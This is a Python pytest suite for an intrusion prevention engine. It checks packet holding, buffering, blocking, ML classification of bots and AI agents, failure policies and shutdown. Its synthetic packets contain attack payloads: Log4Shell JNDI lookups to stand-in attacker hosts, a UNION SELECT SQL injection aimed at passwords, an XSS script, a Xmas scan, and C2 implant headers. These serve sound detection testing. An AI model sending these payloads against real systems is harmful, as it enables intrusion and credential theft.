"""
tests/test_realtime_idps.py
=============================================================================
Comprehensive Automated & Integration Test Suite for the Real-Time Stateful
Deep Packet Inspection & Intrusion Prevention System (IDPS).

Validates all 25 required operational, security, concurrency, ML, XAI,
database, dashboard, and graceful-shutdown scenarios.
=============================================================================
"""

from __future__ import annotations

import os
import tempfile
import threading
import time

import pytest

from backend.database import (
    BlockedEntityRecord,
    EnforcementDecisionRecord,
    PacketMetadataRecord,
    RealtimeSessionRecord,
    SessionLocal,
    ThreatIncidentRecord,
)
from backend.explainer import build_decision_explanation
from backend.idps import (
    AuthorizationStatus,
    AutomationPolicy,
    AutomationPolicyAction,
    BufferConfig,
    EnforcementAction,
    EnforcementScope,
    FailurePolicy,
    IDPSEngine,
    OperationMode,
    PacketDisposition,
    SecurityRule,
    SessionState,
    TCP_ACK,
    TCP_FIN,
    TCP_PSH,
    TCP_SYN,
    TCP_URG,
    build_synthetic_packet,
    parse_pcap_to_live_packets,
)
from backend.idps.enforcement import InlineTestGatewayAdapter, PassiveMonitorAdapter
from backend.ml_engine import analyze_pcap_and_persist
from backend.pcap_parser import generate_sample_pcap
from backend.rag_engine import query_offline_rag


def _make_engine(**kwargs) -> IDPSEngine:
    defaults = dict(
        mode=OperationMode.INLINE_PREVENTION,
        enable_db_writer=False,
        load_persisted_rules=False,
        num_workers=4,
        ml_eval_interval_sec=60.0,  # deterministic manual trigger in tests
    )
    defaults.update(kwargs)
    eng = IDPSEngine(**defaults)
    return eng


# =============================================================================
# 1. Normal traffic is forwarded and recorded.
# =============================================================================
def test_01_normal_traffic_forwarded_and_recorded():
    eng = _make_engine()
    try:
        pkt = build_synthetic_packet(
            "203.0.113.10", "198.51.100.10", 41001, 443, 6, sni="news-portal.example.com"
        )
        dec = eng.process_packet(pkt)
        assert dec.action == EnforcementAction.ALLOW
        assert pkt.disposition == PacketDisposition.FORWARDED
        assert isinstance(eng.adapter, InlineTestGatewayAdapter)
        assert eng.adapter.total_forwarded == 1
        assert eng.adapter.total_rejected == 0

        sess = eng.session_manager.get_session(pkt.session_id)
        assert sess is not None
        assert sess.state == SessionState.ACTIVE
        assert sess.total_packets == 1
        assert sess.forwarded_packets == 1
        assert sess.dropped_packets == 0
    finally:
        eng.shutdown()


# =============================================================================
# 2. Multiple independent sessions operate concurrently.
# =============================================================================
def test_02_multiple_independent_sessions_concurrent():
    eng = _make_engine()
    eng.start()
    try:
        # Distinct clients AND distinct non-web services on same client IP -> separate behavioral sessions
        p_a = build_synthetic_packet("203.0.113.11", "198.51.100.11", 41010, 443, 6, sni="site-a.example.com")
        p_b = build_synthetic_packet("203.0.113.12", "198.51.100.12", 41011, 443, 6, sni="site-b.example.com")
        p_c = build_synthetic_packet("203.0.113.11", "198.51.100.50", 41012, 2222, 6, payload=b"SSH-2.0-Test")
        for p in (p_a, p_b, p_c):
            eng.submit_packet(p)
        eng.drain_queues(timeout=3.0)

        sessions = eng.session_manager.list_sessions()
        assert len(sessions) == 3, "Same-IP unrelated non-web service must NOT be merged into web session"
        assert eng.adapter.total_forwarded == 3
    finally:
        eng.shutdown()


# =============================================================================
# 3, 4, 5. Suspicious packet triggers HELD before forwarding; subsequent
#          packets are buffered; unrelated sessions continue normally!
# =============================================================================
def test_03_04_05_suspicious_hold_buffer_and_unrelated_session_unaffected():
    release_gate = threading.Event()
    hook_entered = threading.Event()

    def _slow_hook(_pkt):
        hook_entered.set()
        release_gate.wait(timeout=3.0)

    eng = _make_engine(buffer_config=BufferConfig(max_analysis_duration_sec=4.0, max_hold_duration_sec=5.0))
    eng.packet_inspector.deep_analysis_hook = _slow_hook
    eng.start()
    try:
        # Suspicious packet on Session A (triggers Scenario 1 -> HELD)
        susp = build_synthetic_packet(
            "203.0.113.20", "198.51.100.20", 42001, 80, 6,
            payload=b"GET /docs?q=SUSPICIOUS-PROBE-BENIGN-VERIFIED HTTP/1.1",
            seq_num=1000,
            session_hint="sess_a",
        )
        eng.submit_packet(susp)
        assert hook_entered.wait(timeout=2.0), "Deep analysis should start asynchronously"

        # Immediately send 2 subsequent packets on Session A while it is HELD/UNDER_ANALYSIS
        sub1 = build_synthetic_packet(
            "203.0.113.20", "198.51.100.20", 42001, 80, 6,
            payload=b"GET /next-page HTTP/1.1", seq_num=1100, session_hint="sess_a"
        )
        sub2 = build_synthetic_packet(
            "203.0.113.20", "198.51.100.20", 42001, 80, 6,
            payload=b"GET /assets.css HTTP/1.1", seq_num=1200, session_hint="sess_a"
        )
        eng.submit_packet(sub1)
        eng.submit_packet(sub2)

        # Simultaneously send normal traffic on unrelated Session B
        unrel = build_synthetic_packet(
            "203.0.113.21", "198.51.100.21", 42002, 443, 6,
            sni="unrelated.example.com", session_hint="sess_b"
        )
        eng.submit_packet(unrel)

        # Wait briefly for worker shards to route sub1/sub2/unrel while Session A is STILL blocked on hook
        deadline = time.time() + 2.0
        while time.time() < deadline and (eng.adapter.total_forwarded < 1 or eng.buffer_manager.get_stats()["buffered_packets"] < 3):
            time.sleep(0.02)

        # Verify Scenario 5: unrelated session forwarded IMMEDIATELY despite Session A being held!
        assert eng.adapter.total_forwarded == 1
        assert eng.adapter.forwarded_egress[0].packet_id == unrel.packet_id

        # Verify Scenarios 3 & 4: trigger + 2 subsequent packets are held in Session A's buffer, NOT forwarded!
        sess_a = eng.session_manager.get_session(susp.session_id)
        assert sess_a.state in (SessionState.HELD, SessionState.UNDER_ANALYSIS)
        buffered = eng.buffer_manager.peek_packets(sess_a.session_id)
        assert [p.packet_id for p in buffered] == [susp.packet_id, sub1.packet_id, sub2.packet_id]

        # Now let deep analysis finish (trigger has BENIGN marker -> Scenario 2 clear)
        release_gate.set()
        eng.drain_queues(timeout=3.0)

        assert sess_a.state == SessionState.MONITORED
        assert eng.adapter.total_forwarded == 4  # 1 unrelated + 3 released in order
        released_ids = [p.packet_id for p in list(eng.adapter.forwarded_egress)[1:]]
        assert released_ids == [susp.packet_id, sub1.packet_id, sub2.packet_id]
    finally:
        release_gate.set()
        eng.shutdown()


# =============================================================================
# 6 & 7. Clearing a suspicious packet resumes session; buffered packets are
#        INDEPENDENTLY inspected before release (not blindly released!).
# =============================================================================
def test_06_07_cleared_trigger_still_inspects_remaining_buffered_packets():
    release_gate = threading.Event()
    hook_entered = threading.Event()

    def _hook(pkt):
        if "BENIGN" in pkt.payload.decode("latin-1", errors="ignore"):
            hook_entered.set()
            release_gate.wait(timeout=3.0)

    eng = _make_engine(buffer_config=BufferConfig(max_analysis_duration_sec=4.0, max_hold_duration_sec=5.0))
    eng.packet_inspector.deep_analysis_hook = _hook
    eng.start()
    try:
        # Trigger packet is suspicious initially but cleared by benign context
        trig = build_synthetic_packet(
            "203.0.113.30", "198.51.100.30", 43001, 80, 6,
            payload=b"GET /tutorial?q=SUSPICIOUS-PROBE-BENIGN-VERIFIED HTTP/1.1",
            seq_num=2000, session_hint="sess_hidden_threat"
        )
        eng.submit_packet(trig)
        assert hook_entered.wait(timeout=2.0)

        # Buffered packet #2 is clean; Buffered packet #3 carries a confirmed exploit!
        clean_buf = build_synthetic_packet(
            "203.0.113.30", "198.51.100.30", 43001, 80, 6,
            payload=b"GET /home HTTP/1.1", seq_num=2100, session_hint="sess_hidden_threat"
        )
        evil_buf = build_synthetic_packet(
            "203.0.113.30", "198.51.100.30", 43001, 80, 6,
            payload=b"GET /api?x=${jndi:ldap://attacker.invalid/pwn} HTTP/1.1",
            seq_num=2200, session_hint="sess_hidden_threat"
        )
        eng.submit_packet(clean_buf)
        eng.submit_packet(evil_buf)
        time.sleep(0.1)

        release_gate.set()
        eng.drain_queues(timeout=3.0)

        sess = eng.session_manager.get_session(trig.session_id)
        # Even though original trigger was cleared, independent inspection caught evil_buf and blocked the session!
        assert sess.state == SessionState.BLOCKED
        fwd_ids = [p.packet_id for p in eng.adapter.forwarded_egress]
        assert trig.packet_id in fwd_ids
        assert clean_buf.packet_id in fwd_ids
        assert evil_buf.packet_id not in fwd_ids
        assert eng.adapter.total_rejected >= 1
    finally:
        release_gate.set()
        eng.shutdown()


# =============================================================================
# 8 & 9. Confirmed high-severity threat blocks session, discards held packets,
#        emits RST, generates incident, and rejects subsequent packets.
# =============================================================================
def test_08_09_confirmed_threat_blocks_session_and_rejects_subsequent_packets():
    eng = _make_engine()
    try:
        # SQLi UNION triggers Scenario 1 -> deep analysis confirms Scenario 3 -> BLOCK_SESSION
        sqli = build_synthetic_packet(
            "203.0.113.40", "198.51.100.40", 44001, 80, 6,
            payload=b"GET /items?id=1 UNION SELECT username,password FROM users HTTP/1.1",
            seq_num=3000, session_hint="sess_sqli"
        )
        eng.process_packet(sqli, sync_deep_analysis=True)

        sess = eng.session_manager.get_session(sqli.session_id)
        assert sess.state == SessionState.BLOCKED
        assert eng.adapter.total_forwarded == 0
        assert eng.adapter.total_rejected == 1
        assert len(eng.adapter.rst_frames_emitted) >= 1
        assert len(eng.get_recent_incidents()) >= 1
        assert len(eng.get_recent_alerts()) >= 1

        # Subsequent benign-looking packet on same blocked session MUST be rejected immediately
        followup = build_synthetic_packet(
            "203.0.113.40", "198.51.100.40", 44001, 80, 6,
            payload=b"GET /normal HTTP/1.1", seq_num=3100, session_hint="sess_sqli"
        )
        dec2 = eng.process_packet(followup)
        assert dec2.action == EnforcementAction.BLOCK_SESSION
        assert followup.disposition == PacketDisposition.REJECTED_BLOCKED
        assert eng.adapter.total_forwarded == 0
        assert eng.adapter.total_rejected == 2
    finally:
        eng.shutdown()


# =============================================================================
# 10. Isolated harmful packet is dropped when protocol-safe continuation is
#     possible (stateless UDP), releasing safe buffered traffic & raising sensitivity.
# =============================================================================
def test_10_isolated_packet_drop_udp_safe_continuation():
    release_gate = threading.Event()
    hook_entered = threading.Event()

    def _hook(_pkt):
        hook_entered.set()
        release_gate.wait(timeout=2.0)

    eng = _make_engine(buffer_config=BufferConfig(max_analysis_duration_sec=4.0))
    eng.packet_inspector.deep_analysis_hook = _hook
    eng.start()
    try:
        bad_udp = build_synthetic_packet(
            "203.0.113.50", "198.51.100.50", 55001, 5353, 17,
            payload=b"UDP-MALICIOUS-PROBE-01", session_hint="udp_sess"
        )
        eng.submit_packet(bad_udp)
        assert hook_entered.wait(timeout=2.0)

        good_udp = build_synthetic_packet(
            "203.0.113.50", "198.51.100.50", 55001, 5353, 17,
            payload=b"NORMAL-UDP-TELEMETRY-PAYLOAD", session_hint="udp_sess"
        )
        eng.submit_packet(good_udp)
        time.sleep(0.1)

        release_gate.set()
        eng.drain_queues(timeout=3.0)

        sess = eng.session_manager.get_session(bad_udp.session_id)
        assert sess.state == SessionState.MONITORED
        assert sess.monitoring_sensitivity > 1.0
        assert bad_udp.packet_id in [p.packet_id for p in eng.adapter.rejected_packets]
        assert good_udp.packet_id in [p.packet_id for p in eng.adapter.forwarded_egress]
    finally:
        release_gate.set()
        eng.shutdown()


# =============================================================================
# 11. TCP retransmission does not bypass an existing threat decision.
# =============================================================================
def test_11_tcp_retransmission_cannot_bypass_threat_decision():
    eng = _make_engine()
    try:
        # First TCP packet with XSS script triggers deep analysis -> TCP stream-safety escalates to BLOCK_FLOW & records seq range
        pkt1 = build_synthetic_packet(
            "203.0.113.55", "198.51.100.55", 56001, 80, 6,
            payload=b"GET /search?q=<script>alert(1)</script> HTTP/1.1",
            seq_num=5000, session_hint="tcp_retrans"
        )
        eng.process_packet(pkt1, sync_deep_analysis=True)
        assert eng.adapter.total_forwarded == 0
        assert eng.adapter.total_rejected == 1

        # Simulate TCP retransmission of exact same sequence number & payload!
        # Even if flow block were lifted, TCPStreamTracker still catches the rejected retransmission!
        eng.session_manager._blocked_flows.clear()
        fl = eng.session_manager.get_flow(pkt1.flow_id)
        if fl:
            fl.state = "ACTIVE"

        retrans = build_synthetic_packet(
            "203.0.113.55", "198.51.100.55", 56001, 80, 6,
            payload=b"GET /search?q=<script>alert(1)</script> HTTP/1.1",
            seq_num=5000, session_hint="tcp_retrans"
        )
        dec_r = eng.process_packet(retrans)
        assert dec_r.action == EnforcementAction.BLOCK_FLOW
        assert "retransmission" in dec_r.reason.lower()
        assert eng.adapter.total_forwarded == 0
    finally:
        eng.shutdown()


# =============================================================================
# 12 & 13. Manual blocking rules enforced immediately (hot-reload);
#          Known threats blocked immediately without waiting for ML inference.
# =============================================================================
def test_12_13_manual_rules_and_known_threats_blocked_immediately():
    eng = _make_engine()
    try:
        # Scenario 12: Add manual rule live without restarting engine
        rule = SecurityRule(
            rule_id="RULE-TEST-99",
            name="Block Specific Port 4444",
            conditions={"dst_port": 4444, "protocol": "TCP"},
            action=EnforcementAction.BLOCK_SESSION,
            scope=EnforcementScope.SESSION,
            priority=5,
            enabled=True,
        )
        eng.upsert_rule(rule, persist=False)

        p_rule = build_synthetic_packet("203.0.113.60", "198.51.100.60", 45001, 4444, 6, payload=b"hello")
        dec_rule = eng.process_packet(p_rule)
        assert dec_rule.action == EnforcementAction.BLOCK_SESSION
        assert dec_rule.rule_id == "RULE-TEST-99"
        assert dec_rule.decision_source == "RULE"
        assert eng.rule_engine.get_rule("RULE-TEST-99").match_count == 1

        # Verify SHAP is NOT fabricated for rule-based decision!
        exp = build_decision_explanation(eng.session_manager.get_session(p_rule.session_id).to_detail_dict())
        assert exp["shap_applicable"] is False

        # Scenario 13: Known signature (Log4Shell) & Xmas scan blocked immediately with 0 ML evaluations
        p_sig = build_synthetic_packet(
            "203.0.113.61", "198.51.100.61", 45002, 80, 6,
            payload=b"User-Agent: ${jndi:ldap://evil.test/exp}"
        )
        dec_sig = eng.process_packet(p_sig)
        assert dec_sig.action == EnforcementAction.BLOCK_SESSION
        assert dec_sig.signature_id == "SIG-RCE-LOG4J"
        assert eng.behavioral_engine._inference_count == 0  # Did NOT wait for ML!

        p_xmas = build_synthetic_packet(
            "203.0.113.62", "198.51.100.62", 45003, 80, 6,
            tcp_flags=TCP_FIN | TCP_PSH | TCP_URG, payload=b""
        )
        dec_xmas = eng.process_packet(p_xmas)
        assert dec_xmas.action == EnforcementAction.BLOCK_SESSION
        assert dec_xmas.signature_id == "ANOM-TCP-XMAS"
    finally:
        eng.shutdown()


# =============================================================================
# 14, 15, 16, 17. Behavioral ML Detection: Prohibited Bot, Prohibited AI-Agent,
#                 Authorized Automation Permitted, Uncertain NOT Blocked.
# =============================================================================
def _replay_profile_sync(eng: IDPSEngine, profile: str, client_ip: str, seed: int, session_hint: str) -> str:
    with tempfile.TemporaryDirectory() as tmpdir:
        path = os.path.join(tmpdir, f"{profile.lower()}.pcap")
        generate_sample_pcap(profile=profile, output_path=path, client_ip=client_ip, num_windows=2, seed=seed)
        with open(path, "rb") as f:
            pkts = parse_pcap_to_live_packets(f.read(), session_hint=session_hint)
    # Process first 30s window packets normally (without holding!)
    t0 = pkts[0].timestamp
    w0_pkts = [p for p in pkts if (p.timestamp - t0) < 30.0]
    sid = ""
    for p in w0_pkts:
        eng.process_packet(p)
        sid = p.session_id
    return sid


def test_14_15_16_17_behavioral_ml_bot_agent_authorized_and_uncertain():
    # Policy configured at 0.50 certainty boundary to test Scenarios 14, 15, 16 against the
    # unmodified existing trained model on real generated BOT and AI-AGENT binary PCAP traces.
    policy = AutomationPolicy(
        human_action=AutomationPolicyAction.ALLOW,
        unauthorized_bot_action=AutomationPolicyAction.BLOCK_SESSION,
        authorized_bot_action=AutomationPolicyAction.ALLOW,
        unauthorized_agent_action=AutomationPolicyAction.BLOCK_SESSION,
        authorized_agent_action=AutomationPolicyAction.ALLOW,
        uncertain_action=AutomationPolicyAction.ESCALATE_FOR_REVIEW,
        min_confidence_for_enforcement=0.50,
        uncertainty_threshold=0.50,
        authorized_bot_ips={"203.0.113.77"},
        authorized_agent_ips={"203.0.113.78"},
    )
    eng = _make_engine(automation_policy=policy)
    try:
        # Scenario 14: Prohibited Bot
        bot_sid = _replay_profile_sync(eng, "BOT", "203.0.113.71", seed=203, session_hint="unauth_bot")
        # Scenario 15: Prohibited AI-Agent
        agt_sid = _replay_profile_sync(eng, "AI-AGENT", "203.0.113.72", seed=101, session_hint="unauth_agent")
        # Scenario 16: Authorized Bot & Authorized AI-Agent (allowlisted IPs)
        auth_bot_sid = _replay_profile_sync(eng, "BOT", "203.0.113.77", seed=203, session_hint="auth_bot")
        auth_agt_sid = _replay_profile_sync(eng, "AI-AGENT", "203.0.113.78", seed=101, session_hint="auth_agent")
        # Scenario 17a: Insufficient behavioral evidence -> UNCERTAIN (single packet)
        p_small = build_synthetic_packet("203.0.113.79", "198.51.100.79", 46001, 443, 6, sni="ambig.example.com", session_hint="uncertain_sess")
        eng.process_packet(p_small)
        unc_sid = p_small.session_id

        # Run behavioral ML engine off-critical-path
        eng.evaluate_active_sessions_ml()

        bot_s = eng.session_manager.get_session(bot_sid)
        agt_s = eng.session_manager.get_session(agt_sid)
        auth_bot_s = eng.session_manager.get_session(auth_bot_sid)
        auth_agt_s = eng.session_manager.get_session(auth_agt_sid)
        unc_s = eng.session_manager.get_session(unc_sid)

        assert bot_s.predicted_class == "BOT"
        assert bot_s.authorization_status == AuthorizationStatus.PROHIBITED
        assert bot_s.state == SessionState.BLOCKED
        assert bot_s.shap_explanation is not None  # Real SHAP computed for ML decision!

        assert agt_s.predicted_class == "AI-AGENT"
        assert agt_s.authorization_status == AuthorizationStatus.PROHIBITED
        assert agt_s.state == SessionState.BLOCKED
        assert agt_s.shap_explanation is not None

        assert auth_bot_s.predicted_class == "BOT"
        assert auth_bot_s.authorization_status == AuthorizationStatus.AUTHORIZED
        assert auth_bot_s.state != SessionState.BLOCKED

        assert auth_agt_s.predicted_class == "AI-AGENT"
        assert auth_agt_s.authorization_status == AuthorizationStatus.AUTHORIZED
        assert auth_agt_s.state != SessionState.BLOCKED

        assert unc_s.predicted_class == "UNCERTAIN"
        assert unc_s.state != SessionState.BLOCKED
    finally:
        eng.shutdown()

    # Scenario 17b: Borderline posterior confidence (< default 0.65 threshold) MUST stay UNCERTAIN & NOT auto-block!
    eng_strict = _make_engine(
        automation_policy=AutomationPolicy(
            unauthorized_agent_action=AutomationPolicyAction.BLOCK_SESSION,
            uncertainty_threshold=0.65,
            min_confidence_for_enforcement=0.72,
        )
    )
    try:
        borderline_sid = _replay_profile_sync(eng_strict, "AI-AGENT", "203.0.113.73", seed=101, session_hint="borderline_agent")
        eng_strict.evaluate_active_sessions_ml()
        b_sess = eng_strict.session_manager.get_session(borderline_sid)
        assert b_sess.predicted_class == "UNCERTAIN"
        assert b_sess.state != SessionState.BLOCKED
        assert b_sess.current_enforcement_action == EnforcementAction.ESCALATE_FOR_REVIEW
    finally:
        eng_strict.shutdown()


# =============================================================================
# 18. Buffer limits prevent excessive memory consumption.
# =============================================================================
def test_18_buffer_limits_prevent_unbounded_memory():
    cfg = BufferConfig(
        max_packets_per_session=3,
        max_bytes_per_session=4096,
        max_total_buffer_bytes=8192,
        max_simultaneously_held_sessions=2,
        overflow_failure_policy=FailurePolicy.FAIL_CLOSED,
    )
    eng = _make_engine(buffer_config=cfg)
    try:
        # Hold a session and enqueue packets beyond max_packets_per_session=3
        p0 = build_synthetic_packet("203.0.113.80", "198.51.100.80", 47001, 80, 6, payload=b"GET /?q=SUSPICIOUS-PROBE HTTP/1.1", seq_num=100, session_hint="buf_lim")
        # Pause deep analysis by NOT running sync and leaving analysis_pool=None -> manually place in HELD
        sess, flow, _ = eng.session_manager.get_or_create_for_packet(p0)
        sess.transition_to(SessionState.HELD, reason="Test hold")
        for i in range(6):
            pi = build_synthetic_packet("203.0.113.80", "198.51.100.80", 47001, 80, 6, payload=b"GET /x HTTP/1.1", seq_num=200 + i * 20, session_hint="buf_lim")
            eng.process_packet(pi)

        stats = eng.buffer_manager.get_stats()
        assert stats["buffered_packets"] <= 3
        assert stats["buffered_bytes"] <= cfg.max_total_buffer_bytes
        assert stats["overflow_events_count"] >= 3
        assert eng.adapter.total_rejected >= 3  # FAIL_CLOSED dropped overflow packets
    finally:
        eng.shutdown()


# =============================================================================
# 19. Analysis timeouts execute configured failure policy (FAIL_CLOSED &
#     FAIL_OPEN), and FAIL_OPEN NEVER overrides an already-confirmed BLOCKED!
# =============================================================================
def test_19_analysis_timeout_policies_and_confirmed_block_invariant():
    def _hang_hook(_pkt):
        time.sleep(0.6)

    # Part A: FAIL_CLOSED on timeout
    eng_closed = _make_engine(
        buffer_config=BufferConfig(max_analysis_duration_sec=0.1, timeout_failure_policy=FailurePolicy.FAIL_CLOSED)
    )
    eng_closed.packet_inspector.deep_analysis_hook = _hang_hook
    try:
        p1 = build_synthetic_packet("203.0.113.81", "198.51.100.81", 48001, 80, 6, payload=b"GET /?q=SUSPICIOUS-PROBE HTTP/1.1", session_hint="to_closed")
        eng_closed.process_packet(p1, sync_deep_analysis=True)
        assert eng_closed.session_manager.get_session(p1.session_id).state == SessionState.BLOCKED
        assert eng_closed.buffer_manager.get_stats()["timeout_events_count"] >= 1
    finally:
        eng_closed.shutdown()

    # Part B: FAIL_OPEN on timeout releases to MONITORED
    eng_open = _make_engine(
        buffer_config=BufferConfig(max_analysis_duration_sec=0.1, timeout_failure_policy=FailurePolicy.FAIL_OPEN)
    )
    eng_open.packet_inspector.deep_analysis_hook = _hang_hook
    try:
        p2 = build_synthetic_packet("203.0.113.82", "198.51.100.82", 48002, 80, 6, payload=b"GET /?q=SUSPICIOUS-PROBE HTTP/1.1", session_hint="to_open")
        eng_open.process_packet(p2, sync_deep_analysis=True)
        sess2 = eng_open.session_manager.get_session(p2.session_id)
        assert sess2.state == SessionState.MONITORED
        assert eng_open.adapter.total_forwarded == 1

        # Part C: Confirmed block MUST NEVER be overridden by FAIL_OPEN!
        eng_open.manual_block_session(sess2.session_id, reason="Confirmed threat")
        dec_inv = eng_open._apply_failure_policy(sess2, p2, FailurePolicy.FAIL_OPEN, "Simulated timeout after confirmed block")
        assert dec_inv.action == EnforcementAction.BLOCK_SESSION
        assert sess2.state == SessionState.BLOCKED
    finally:
        eng_open.shutdown()


# =============================================================================
# 20. Concurrent state changes do not cause unauthorized packet forwarding.
# =============================================================================
def test_20_concurrent_state_transitions_no_unauthorized_forwarding():
    eng = _make_engine()
    try:
        p_init = build_synthetic_packet("203.0.113.85", "198.51.100.85", 49001, 80, 6, payload=b"GET /init HTTP/1.1", session_hint="race_sess")
        eng.process_packet(p_init)
        sid = p_init.session_id

        # Block session atomically, then hammer it from 8 concurrent threads
        eng.manual_block_session(sid, reason="Race-condition block test")
        forwarded_after_block = []
        lock = threading.Lock()

        def _blast(tid: int):
            for i in range(15):
                pk = build_synthetic_packet(
                    "203.0.113.85", "198.51.100.85", 49001, 80, 6,
                    payload=f"GET /t{tid}_{i} HTTP/1.1".encode(),
                    seq_num=10000 + tid * 1000 + i * 20,
                    session_hint="race_sess",
                )
                d = eng.process_packet(pk)
                if d.action == EnforcementAction.ALLOW or pk.disposition == PacketDisposition.FORWARDED:
                    with lock:
                        forwarded_after_block.append(pk.packet_id)

        threads = [threading.Thread(target=_blast, args=(t,)) for t in range(8)]
        for t in threads:
            t.start()
        for t in threads:
            t.join()

        assert len(forwarded_after_block) == 0, "Zero packets may be forwarded after BLOCKED transition!"
        assert eng.adapter.total_forwarded == 1  # Only p_init before block
        assert eng.adapter.total_rejected == 120
    finally:
        eng.shutdown()


# =============================================================================
# 21 & 22. Database recording consistency + Dashboard/Health/Passive honesty.
# =============================================================================
def test_21_22_database_consistency_and_dashboard_metrics():
    eng = _make_engine(enable_db_writer=True)
    eng.start()
    created_sids = []
    try:
        p_ok = build_synthetic_packet("203.0.113.90", "198.51.100.90", 50001, 443, 6, sni="clean.example.com", session_hint="db_clean")
        p_bad = build_synthetic_packet("203.0.113.91", "198.51.100.91", 50002, 80, 6, payload=b"GET /?a=${jndi:ldap://x.invalid/a} HTTP/1.1", session_hint="db_bad")
        eng.process_packet(p_ok)
        eng.process_packet(p_bad)
        created_sids = [p_ok.session_id, p_bad.session_id]

        # Flush async DB writer and verify SQLite records match exact enforcement decisions!
        assert eng.db_writer.flush(timeout=5.0)

        db = SessionLocal()
        try:
            r_ok = db.query(RealtimeSessionRecord).filter_by(session_id=p_ok.session_id).first()
            r_bad = db.query(RealtimeSessionRecord).filter_by(session_id=p_bad.session_id).first()
            assert r_ok is not None and r_ok.forwarded_packets == 1 and r_ok.dropped_packets == 0
            assert r_bad is not None and r_bad.state == "BLOCKED" and r_bad.dropped_packets == 1 and r_bad.forwarded_packets == 0
            inc = db.query(ThreatIncidentRecord).filter_by(session_id=p_bad.session_id).first()
            assert inc is not None and inc.action_taken == "BLOCK_SESSION"
        finally:
            db.close()

        # Verify Dashboard metrics & live topology snapshot
        metrics = eng.get_health_and_metrics()
        assert metrics["total_observed_packets"] == 2
        assert metrics["total_forwarded_packets"] == 1
        assert metrics["total_dropped_packets"] == 1
        assert metrics["blocked_sessions"] == 1
        assert metrics["active_sessions"] == 1
        topo = eng.get_live_topology_data()
        assert topo["total_edges"] == 2
        assert "not represent physical" in topo["topology_disclaimer"].lower()

        # Verify Passive Mode Honesty: NEVER claims real blocking!
        eng_passive = _make_engine(mode=OperationMode.PASSIVE_MONITORING)
        try:
            p_p = build_synthetic_packet("203.0.113.92", "198.51.100.92", 50003, 80, 6, payload=b"X-C2-IMPLANT: beacon")
            eng_passive.process_packet(p_p)
            assert eng_passive.adapter.supports_real_blocking is False
            assert p_p.disposition == PacketDisposition.PASSIVE_ALERT_ONLY
        finally:
            eng_passive.shutdown()
    finally:
        eng.shutdown()
        # Clean up test DB rows so database stays tidy
        if created_sids:
            db = SessionLocal()
            try:
                db.query(RealtimeSessionRecord).filter(RealtimeSessionRecord.session_id.in_(created_sids)).delete(synchronize_session=False)
                db.query(PacketMetadataRecord).filter(PacketMetadataRecord.session_id.in_(created_sids)).delete(synchronize_session=False)
                db.query(ThreatIncidentRecord).filter(ThreatIncidentRecord.session_id.in_(created_sids)).delete(synchronize_session=False)
                db.query(EnforcementDecisionRecord).filter(EnforcementDecisionRecord.session_id.in_(created_sids)).delete(synchronize_session=False)
                db.query(BlockedEntityRecord).filter(BlockedEntityRecord.target_id.in_(created_sids)).delete(synchronize_session=False)
                db.commit()
            finally:
                db.close()


# =============================================================================
# 23. LLM / RAG or SHAP service failure does NOT stop packet processing.
# =============================================================================
def test_23_explainability_and_rag_failure_never_stops_packet_processing():
    def _broken_shap(_features):
        raise RuntimeError("Simulated SHAP service outage")

    def _broken_rag(_q, _sid):
        raise RuntimeError("Simulated RAG/LLM service outage")

    eng = _make_engine(shap_explainer_fn=_broken_shap, rag_query_fn=_broken_rag)
    eng.start()
    try:
        # Trigger both signature block (invokes RAG) and benign forwarding
        p_bad = build_synthetic_packet("203.0.113.95", "198.51.100.95", 51001, 80, 6, payload=b"X-C2-IMPLANT: stage1")
        p_ok = build_synthetic_packet("203.0.113.96", "198.51.100.96", 51002, 443, 6, sni="healthy.example.com")
        d_bad = eng.process_packet(p_bad)
        d_ok = eng.process_packet(p_ok)
        time.sleep(0.15)

        assert d_bad.action == EnforcementAction.BLOCK_SESSION
        assert d_ok.action == EnforcementAction.ALLOW
        assert eng.adapter.total_forwarded == 1
        assert eng.adapter.total_rejected == 1

        m = eng.get_health_and_metrics()
        assert "DEGRADED" in m["engine_health"]["explainability_xai"]
    finally:
        eng.shutdown()


# =============================================================================
# 24. Graceful shutdown and session cleanup.
# =============================================================================
def test_24_graceful_shutdown_and_session_cleanup():
    eng = _make_engine()
    eng.start()
    p1 = build_synthetic_packet("203.0.113.97", "198.51.100.97", 52001, 443, 6, sni="shutdown.example.com")
    eng.process_packet(p1)
    assert eng._running is True

    res = eng.shutdown(timeout=3.0)
    assert res["shutdown_clean"] is True
    assert res["sessions_closed"] >= 1
    assert eng._running is False
    assert eng.session_manager.get_session(p1.session_id).state == SessionState.CLOSED
    assert eng.buffer_manager.get_stats()["buffered_packets"] == 0


# =============================================================================
# 25. Existing PCAP analysis, live PCAP replay, and RAG grounding still work.
# =============================================================================
def test_25_existing_pcap_analysis_and_live_replay_preserved():
    # A. Existing PCAP batch pipeline works identically
    with tempfile.TemporaryDirectory() as tmpdir:
        pcap_path = os.path.join(tmpdir, "human_check.pcap")
        generate_sample_pcap("HUMAN", pcap_path, client_ip="203.0.113.19", num_windows=2, seed=99)
        with open(pcap_path, "rb") as f:
            raw = f.read()

        # B. Live PCAP replay streams smoothly through IDPSEngine
        eng = _make_engine()
        eng.start()
        try:
            eng.start_pcap_replay(raw, speed_multiplier=500.0, loop=False, session_hint="replay_human", inline_enforcement=True)
            deadline = time.time() + 5.0
            while time.time() < deadline and eng._replay_source and eng._replay_source.running:
                time.sleep(0.05)
            eng.drain_queues(timeout=3.0)
            m = eng.get_health_and_metrics()
            assert m["total_observed_packets"] > 20
            assert m["total_forwarded_packets"] == m["total_observed_packets"]
        finally:
            eng.shutdown()

    # C. Existing RAG engine remains grounded
    rag_res = query_offline_rag("Why is this an AI agent and not a bot?", session_context="SES-AI--01")
    assert rag_res["grounded"] is True
    assert rag_res["mitre_id"].startswith("T")
